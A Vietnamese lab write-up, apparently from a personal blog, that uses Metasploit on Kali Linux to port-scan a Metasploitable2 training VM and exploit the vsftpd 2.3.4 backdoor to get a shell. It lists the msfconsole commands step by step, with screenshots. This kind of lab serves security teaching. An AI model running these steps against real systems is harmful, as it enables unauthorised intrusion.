---
title: "LAB C3 - Khai thác lỗ hổng bảo mật FTP Server"
date: 2021-06-16
category: "LEGAL-HACKING"
excerpt: "- Metasploitable2 và kali-linux"
draft: false
---Chuẩn bị 2 máy:

- Metasploitable2 và kali-linux

Tiến hành scanport tìm lỗ hổng:

Máy kali-linux mở terminal:

- msfdb init
- msfconsole
- msf6 > use auxiliary/scanner/portscan/tcp
- show options (để kiểm tra) lúc này chưa set ip máy cần scan.

![](/images/lab-c3-khai-thac-lo-hong-bao-mat-ftp-server-image-45.png)

- msf6 > auxiliary(scanner/portscan/tcp) > set RHOST 10.0.2.5
- RHOST => 10.0.2.5

![](/images/lab-c3-khai-thac-lo-hong-bao-mat-ftp-server-image-46.png)

- Sau khi set RHORTS ip máy metasploit2 có địa chỉ ip 10.0.2.5
- msf6 auxiliary(scanner/portscan/tcp) > run

![](/images/lab-c3-khai-thac-lo-hong-bao-mat-ftp-server-image-47.png)

- metasploit2 đang mở những port 22, 25, 23, 21, 53, 80, 111, 139… như hình

tiếp theo ta sẽ tiến hành tấn công vào ftp:

msf6 auxiliary(scanner/portscan/tcp) > back (dùng để lùi về trước)

msf6 > search vsftp (dùng để tìm payload ftp)

![](/images/lab-c3-khai-thac-lo-hong-bao-mat-ftp-server-image-48.png)

Dùng lệnh tiến hành backdoor:

msf6 > use exploit/unix/ftp/vsftpd\_234\_backdoor

![](/images/lab-c3-khai-thac-lo-hong-bao-mat-ftp-server-image-49.png)

Sau khi đã set RHORTS 10.0.2.5 (ip máy nạn nhân là máy metasploit2) dùng lệnh run khỏi chạy shell:

![](/images/lab-c3-khai-thac-lo-hong-bao-mat-ftp-server-image-50.png)

Như vậy ta đã vào đc ftp máy metasploit2 rồi
